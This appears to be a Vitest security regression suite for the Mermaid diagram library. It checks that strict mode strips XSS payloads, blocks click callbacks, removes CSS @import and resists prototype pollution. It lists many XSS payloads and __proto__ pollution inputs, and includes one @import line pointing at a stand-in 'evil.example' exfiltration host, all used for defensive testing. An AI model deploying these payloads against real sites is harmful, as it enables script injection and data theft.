import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';
import { addDiagrams } from '../diagram-api/diagram-orchestration.js';
import { sanitizeText } from '../diagrams/common/common.js';
import { mermaidAPI } from '../mermaidAPI.js';
import { formatUrl } from '../utils.js';
import { hasDangerousCssUrl } from '../utils/sanitizeDirective.js';

const XSS_PAYLOADS = [
  '<script>alert(1)</script>',
  '<ScRiPt>alert(1)</ScRiPt>',
  '<img src=x onerror=alert(1)>',
  '<img/src="x"/onerror=alert(1)>',
  '<svg onload=alert(1)>',
  '<svg/onload=alert(1)>',
  '<svg><animate attributeName="href" values="javascript:alert(1)"></animate></svg>',
  '<svg><set attributeName="onmouseover" to="alert(1)"></set></svg>',
  '<svg><use href="data:image/svg+xml,<svg id=x xmlns=http://www.w3.org/2000/svg/>#x"></use></svg>',
  '<details open ontoggle=alert(1)>info</details>',
  '<iframe src="javascript:alert(1)"></iframe>',
  '<a href="javascript:alert(1)">click</a>',
  '<a href="JaVaScRiPt:alert(1)">mixed</a>',
  '<a href="vbscript:msgbox(1)">vb</a>',
  '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">data</a>',
  '<foreignObject><body onload=alert(1)></body></foreignObject>',
] as const;

const DANGEROUS_URL_PAYLOADS = [
  'javascript:alert(1)',
  'JaVaScRiPt:alert(1)',
  '  javascript:alert(1)',
  'vbscript:msgbox(1)',
  'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
] as const;

const DANGEROUS_PROTOCOL_REGEX = /^(?:javascript|vbscript):|^data:text\/html/i;
const CSS_EXPRESSION_REGEX = /\bexpression\s*\(/i;

function normalizeProtocolCandidate(rawValue: string): string {
  let cleaned = '';
  for (const ch of rawValue) {
    const code = ch.codePointAt(0) ?? 0;
    if (code > 0x20 && code !== 0x7f) {
      cleaned += ch;
    }
  }
  return cleaned;
}

/**
 * Parses rendered SVG markup with DOMParser and enforces strict-mode security invariants:
 * valid non-error SVG output, no `<script>`, `<iframe>`, `<animate>`, or `<set>` elements,
 * no external/dangerous `<use>` references, no inline `on*` event handler attributes,
 * no executable `javascript:`/`vbscript:`/`data:text/html` URL attributes, and no dangerous
 * CSS `@import`, `url(data:/javascript:/vbscript:)`, or `expression(` in `<style>` or inline `style`.
 */
function assertSafeRenderedSvg(svg: string): void {
  expect(svg).toContain('<svg');
  expect(svg).not.toContain('Syntax error in text');
  expect(svg).not.toMatch(/<script[\s/>]/i);
  expect(svg).not.toMatch(/<iframe[\s/>]/i);

  const parser = new DOMParser();
  const doc = parser.parseFromString(svg, 'text/html');

  expect(doc.querySelectorAll('script')).toHaveLength(0);
  expect(doc.querySelectorAll('iframe')).toHaveLength(0);
  expect(doc.querySelectorAll('animate, set')).toHaveLength(0);

  const allElements = [...doc.querySelectorAll('*')];
  for (const element of allElements) {
    const tagName = element.tagName.toLowerCase();
    for (const attr of [...element.attributes]) {
      const name = attr.name.toLowerCase();
      expect(
        name,
        `Unexpected inline event handler "${attr.name}" on <${element.tagName}>`
      ).not.toMatch(/^on[a-z]+$/);

      if (
        name === 'href' ||
        name === 'xlink:href' ||
        name === 'src' ||
        name === 'action' ||
        name === 'formaction'
      ) {
        const normalized = normalizeProtocolCandidate(attr.value);
        expect(normalized, `Dangerous URL "${attr.value}" in attribute "${attr.name}"`).not.toMatch(
          DANGEROUS_PROTOCOL_REGEX
        );
        if (tagName === 'use' && (name === 'href' || name === 'xlink:href')) {
          expect(
            normalized.startsWith('#'),
            `External or non-fragment <use ${attr.name}="${attr.value}"> is disallowed`
          ).toBe(true);
        }
      }

      if (name === 'style') {
        expect(
          hasDangerousCssUrl(attr.value),
          `Dangerous CSS url() in inline style "${attr.value}"`
        ).toBe(false);
        expect(
          attr.value,
          `Dangerous CSS expression() in inline style "${attr.value}"`
        ).not.toMatch(CSS_EXPRESSION_REGEX);
      }
    }
  }

  for (const styleEl of [...doc.querySelectorAll('style')]) {
    const cssText = styleEl.textContent ?? '';
    expect(cssText).not.toMatch(/@import\b/i);
    expect(hasDangerousCssUrl(cssText)).toBe(false);
    expect(cssText).not.toMatch(CSS_EXPRESSION_REGEX);
  }
}

describe('Core XSS & Strict-Mode Security Regression Suite', () => {
  let originalGetBBox: PropertyDescriptor | undefined;
  let originalGetComputedTextLength: PropertyDescriptor | undefined;
  let originalImageComplete: PropertyDescriptor | undefined;
  let renderSeq = 0;

  const nextId = (prefix: string): string => `${prefix}-${++renderSeq}`;

  beforeAll(() => {
    addDiagrams();
    originalGetBBox = Object.getOwnPropertyDescriptor(Element.prototype, 'getBBox');
    originalGetComputedTextLength = Object.getOwnPropertyDescriptor(
      Element.prototype,
      'getComputedTextLength'
    );
    originalImageComplete = Object.getOwnPropertyDescriptor(HTMLImageElement.prototype, 'complete');

    Object.defineProperty(Element.prototype, 'getBBox', {
      configurable: true,
      writable: true,
      value: () => ({ x: 0, y: 0, width: 120, height: 40 }),
    });
    Object.defineProperty(Element.prototype, 'getComputedTextLength', {
      configurable: true,
      writable: true,
      value: () => 80,
    });
    // JSDOM does not fetch remote images or fire load/error events; `configureLabelImages`
    // currently waits indefinitely when `img.complete` is false.
    Object.defineProperty(HTMLImageElement.prototype, 'complete', {
      configurable: true,
      get: () => true,
    });
  });

  afterAll(() => {
    mermaidAPI.globalReset();
    if (originalGetBBox) {
      Object.defineProperty(Element.prototype, 'getBBox', originalGetBBox);
    } else {
      Reflect.deleteProperty(Element.prototype, 'getBBox');
    }
    if (originalGetComputedTextLength) {
      Object.defineProperty(
        Element.prototype,
        'getComputedTextLength',
        originalGetComputedTextLength
      );
    } else {
      Reflect.deleteProperty(Element.prototype, 'getComputedTextLength');
    }
    if (originalImageComplete) {
      Object.defineProperty(HTMLImageElement.prototype, 'complete', originalImageComplete);
    } else {
      Reflect.deleteProperty(HTMLImageElement.prototype, 'complete');
    }
  });

  beforeEach(() => {
    document.body.innerHTML = '';
    mermaidAPI.initialize({
      securityLevel: 'strict',
      logLevel: 'fatal',
      flowchart: { htmlLabels: true },
    });
  });

  afterEach(() => {
    document.body.innerHTML = '';
  });

  describe('sanitizeText and formatUrl strict-mode primitives', () => {
    it('strips scripts, event handlers, iframes, and style tags in sanitizeText', () => {
      const strictConfig = mermaidAPI.getConfig();
      const parser = new DOMParser();

      for (const payload of XSS_PAYLOADS) {
        const sanitized = sanitizeText(payload, strictConfig);
        expect(sanitized).not.toMatch(/<script[\s/>]/i);
        expect(sanitized).not.toMatch(/<iframe[\s/>]/i);

        const doc = parser.parseFromString(`<div>${sanitized}</div>`, 'text/html');
        expect(doc.querySelectorAll('script')).toHaveLength(0);
        expect(doc.querySelectorAll('iframe')).toHaveLength(0);
        expect(doc.querySelectorAll('style')).toHaveLength(0);
        for (const el of [...doc.querySelectorAll('*')]) {
          for (const attr of [...el.attributes]) {
            const name = attr.name.toLowerCase();
            expect(name).not.toMatch(/^on[a-z]+$/);
            if (name === 'href' || name === 'src' || name === 'xlink:href') {
              expect(normalizeProtocolCandidate(attr.value)).not.toMatch(DANGEROUS_PROTOCOL_REGEX);
            }
          }
        }
      }

      const styleSanitized = sanitizeText('<style>body{display:none}</style>safe', strictConfig);
      expect(styleSanitized).not.toMatch(/<style/i);
      expect(styleSanitized).toContain('safe');
    });

    it('neutralizes javascript:, vbscript:, and data:text/html URLs in formatUrl', () => {
      const strictConfig = mermaidAPI.getConfig();
      for (const badUrl of DANGEROUS_URL_PAYLOADS) {
        const formatted = formatUrl(badUrl, strictConfig) ?? '';
        expect(normalizeProtocolCandidate(formatted)).not.toMatch(DANGEROUS_PROTOCOL_REGEX);
      }
      expect(formatUrl('https://mermaid.js.org/docs', strictConfig)).toBe(
        'https://mermaid.js.org/docs'
      );
    });
  });

  describe('Strict-mode SVG render XSS resistance across all 6 core diagrams', () => {
    it('Flowchart (htmlLabels: true & false): neutralizes XSS payloads in node labels, edge labels, subgraphs, and links', async () => {
      const diagram = [
        'flowchart TD',
        '  subgraph SG["<svg onload=alert(1)>Subgraph"]',
        '    A["<script>alert(1)</script>Alpha"]',
        '    B["<img src=x onerror=alert(1)>Beta"]',
        '    C["<iframe src=\'javascript:alert(1)\'></iframe>Gamma"]',
        '    D["<a href=\'javascript:alert(1)\'>Link</a>Delta"]',
        '    E["<foreignObject><body onload=alert(1)></body></foreignObject>Eps"]',
        '    F["<details open ontoggle=alert(1)>Toggle</details>Zeta"]',
        "    G[\"<svg><animate attributeName='href' values='javascript:alert(1)'></animate><set attributeName='onmouseover' to='alert(1)'></set></svg>Eta\"]",
        '  end',
        '  A -->|"<img/src=\'x\'/onerror=alert(1)>edge"| B',
        '  B --> C',
        '  C --> D',
        '  D --> E',
        '  E --> F',
        '  F --> G',
        '  click A "javascript:alert(1)" "tooltip"',
        '  click B "vbscript:msgbox(1)" "vb tooltip"',
        '  click C "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==" "data tooltip"',
      ].join('\n');

      const { svg: htmlSvg } = await mermaidAPI.render(nextId('xss-flow-html'), diagram);
      assertSafeRenderedSvg(htmlSvg);
      expect(htmlSvg).toContain('Alpha');
      expect(htmlSvg).toContain('Beta');

      mermaidAPI.initialize({
        securityLevel: 'strict',
        logLevel: 'fatal',
        flowchart: { htmlLabels: false },
      });
      const { svg: textSvg } = await mermaidAPI.render(nextId('xss-flow-text'), diagram);
      assertSafeRenderedSvg(textSvg);
      expect(textSvg).toContain('Alpha');
      expect(textSvg).toContain('Beta');
    });

    it('Sequence: neutralizes XSS payloads in participants, messages, notes, and actor links', async () => {
      const diagram = [
        'sequenceDiagram',
        '  participant A as <script>alert(1)</script>Alice',
        '  participant B as <img src=x onerror=alert(1)>Bob',
        '  link A: BadJS @ javascript:alert(1)',
        '  link B: BadVB @ vbscript:msgbox(1)',
        '  A->>B: <svg onload=alert(1)>Hello <a href="javascript:alert(1)">x</a>',
        '  Note over A,B: <iframe src="javascript:alert(1)"></iframe><img src=x onerror=alert(1)>',
        '  B-->>A: <foreignObject><body onload=alert(1)></body></foreignObject>Done',
      ].join('\n');

      const { svg } = await mermaidAPI.render(nextId('xss-seq'), diagram);
      assertSafeRenderedSvg(svg);
      expect(svg).toContain('Alice');
      expect(svg).toContain('Bob');
    });

    it('ER: neutralizes XSS payloads in entity aliases, attributes, and relationship labels', async () => {
      const diagram = [
        'erDiagram',
        '  USER["<img src=x onerror=alert(1)>User"] {',
        '    int id PK "<script>alert(1)</script>pk"',
        '    string bio "<svg onload=alert(1)>bio"',
        '  }',
        '  ORDER["<iframe src=\'javascript:alert(1)\'></iframe>Order"] {',
        '    int order_id PK "<a href=\'javascript:alert(1)\'>click</a>"',
        '  }',
        '  USER ||--o{ ORDER : "<img src=x onerror=alert(1)>places"',
      ].join('\n');

      const { svg } = await mermaidAPI.render(nextId('xss-er'), diagram);
      assertSafeRenderedSvg(svg);
      expect(svg).toContain('USER');
      expect(svg).toContain('User');
      expect(svg).toContain('places');
    });

    it('State v2: neutralizes XSS payloads in state descriptions, transitions, and notes', async () => {
      const diagram = [
        'stateDiagram-v2',
        '  [*] --> S1',
        '  S1 : <script>alert(1)</script>Idle',
        '  S2 : <img src=x onerror=alert(1)>Active',
        '  S3 : <svg onload=alert(1)>Done',
        '  S1 --> S2 : <a href="javascript:alert(1)">go</a>',
        '  S2 --> S3 : <iframe src="javascript:alert(1)"></iframe>finish',
        '  note right of S2',
        '    <foreignObject><body onload=alert(1)></body></foreignObject>',
        '  end note',
        '  S3 --> [*]',
      ].join('\n');

      const { svg } = await mermaidAPI.render(nextId('xss-state'), diagram);
      assertSafeRenderedSvg(svg);
      expect(svg).toContain('Idle');
      expect(svg).toContain('Active');
    });

    it('Class: neutralizes XSS payloads in class labels, members, notes, and click URLs', async () => {
      const diagram = [
        'classDiagram',
        '  class Service["<script>alert(1)</script>Service"] {',
        '    +String name',
        '    +run() void',
        '  }',
        '  class Worker["<img src=x onerror=alert(1)>Worker"]',
        '  Service --> Worker : <svg onload=alert(1)>calls',
        "  note for Service \"<iframe src='javascript:alert(1)'></iframe><a href='javascript:alert(1)'>x</a>\"",
        '  link Service "javascript:alert(1)" "bad link"',
        '  link Worker "vbscript:msgbox(1)" "bad vb"',
      ].join('\n');

      const { svg } = await mermaidAPI.render(nextId('xss-class'), diagram);
      assertSafeRenderedSvg(svg);
      expect(svg).toContain('Service');
      expect(svg).toContain('Worker');
    });

    it('Gantt: neutralizes XSS payloads in title, sections, tasks, and click URLs', async () => {
      const diagram = [
        'gantt',
        '  title <script>alert(1)</script>Release',
        '  dateFormat YYYY-MM-DD',
        '  section <img src=x onerror=alert(1)>Phase 1',
        '    <svg onload=alert(1)>Build :t1, 2026-01-01, 2d',
        '    <iframe src="javascript:alert(1)"></iframe>Verify :t2, after t1, 2d',
        '  click t1 href "javascript:alert(1)"',
        '  click t2 href "vbscript:msgbox(1)"',
      ].join('\n');

      const { svg } = await mermaidAPI.render(nextId('xss-gantt'), diagram);
      assertSafeRenderedSvg(svg);
      expect(svg).toContain('Release');
      expect(svg).toContain('Build');
    });
  });

  describe('Strict-mode click callback blocking, CSS @import stripping, and prototype-pollution immunity', () => {
    it('does NOT bind or invoke window callbacks on click in strict mode (Flowchart, Class, Gantt)', async () => {
      const sentinelName = '__mermaidStrictXssCallbackProbe';
      const spy = vi.fn();
      Object.defineProperty(window, sentinelName, {
        configurable: true,
        writable: true,
        value: spy,
      });

      try {
        const diagrams: { source: string; sentinel: string }[] = [
          {
            source: `flowchart TD\n  A[Click Me]\n  click A ${sentinelName} "tooltip"`,
            sentinel: 'Click Me',
          },
          {
            source: `classDiagram\n  class Target\n  click Target call ${sentinelName}() "tooltip"`,
            sentinel: 'Target',
          },
          {
            source: `gantt\n  dateFormat YYYY-MM-DD\n  section S\n  TaskA :t1, 2026-01-01, 2d\n  click t1 call ${sentinelName}()`,
            sentinel: 'TaskA',
          },
        ];

        for (const { source, sentinel } of diagrams) {
          const { svg, bindFunctions } = await mermaidAPI.render(nextId('strict-cb'), source);
          assertSafeRenderedSvg(svg);
          expect(svg).toContain(sentinel);

          const host = document.createElement('div');
          host.innerHTML = svg;
          document.body.appendChild(host);
          bindFunctions?.(host);

          for (const clickable of [...host.querySelectorAll('.clickable, g, rect, a')]) {
            clickable.dispatchEvent(new MouseEvent('click', { bubbles: true }));
          }
          host.remove();
        }

        expect(spy).not.toHaveBeenCalled();
      } finally {
        Reflect.deleteProperty(window, sentinelName);
      }
    });

    it('strips CSS @import directives injected via init themeCSS in strict mode', async () => {
      const diagram = [
        '%%{init: {"themeCSS": "@import url(https://evil.example/exfil.css); .node rect { fill: #eee; }"}}%%',
        'flowchart TD',
        '  A[Safe] --> B[Node]',
      ].join('\n');

      const { svg } = await mermaidAPI.render(nextId('css-import'), diagram);
      assertSafeRenderedSvg(svg);
      expect(svg).toContain('Safe');
      expect(svg).toContain('Node');
    });

    it('blocks prototype pollution via __proto__ and constructor in init directives and YAML frontmatter', async () => {
      const initPollution = [
        '%%{init: {"__proto__": {"mermaidLabPollutedA": "pwned"}, "constructor": {"prototype": {"mermaidLabPollutedB": "pwned"}}, "theme": "default"}}%%',
        'flowchart TD',
        '  A[AlphaInit] --> B[BetaInit]',
      ].join('\n');

      const frontmatterPollution = [
        '---',
        'config:',
        '  __proto__:',
        '    mermaidLabPollutedC: pwned',
        '  constructor:',
        '    prototype:',
        '      mermaidLabPollutedD: pwned',
        '  theme: default',
        '---',
        'flowchart TD',
        '  A[AlphaYaml] --> B[BetaYaml]',
      ].join('\n');

      const res1 = await mermaidAPI.render(nextId('proto-init'), initPollution);
      assertSafeRenderedSvg(res1.svg);
      expect(res1.svg).toContain('AlphaInit');

      const res2 = await mermaidAPI.render(nextId('proto-yaml'), frontmatterPollution);
      assertSafeRenderedSvg(res2.svg);
      expect(res2.svg).toContain('AlphaYaml');

      const cleanObj: Record<string, unknown> = {};
      expect(cleanObj.mermaidLabPollutedA).toBeUndefined();
      expect(cleanObj.mermaidLabPollutedB).toBeUndefined();
      expect(cleanObj.mermaidLabPollutedC).toBeUndefined();
      expect(cleanObj.mermaidLabPollutedD).toBeUndefined();
      expect(Object.prototype).not.toHaveProperty('mermaidLabPollutedA');
      expect(Object.prototype).not.toHaveProperty('mermaidLabPollutedB');
      expect(Object.prototype).not.toHaveProperty('mermaidLabPollutedC');
      expect(Object.prototype).not.toHaveProperty('mermaidLabPollutedD');
    });
  });
});
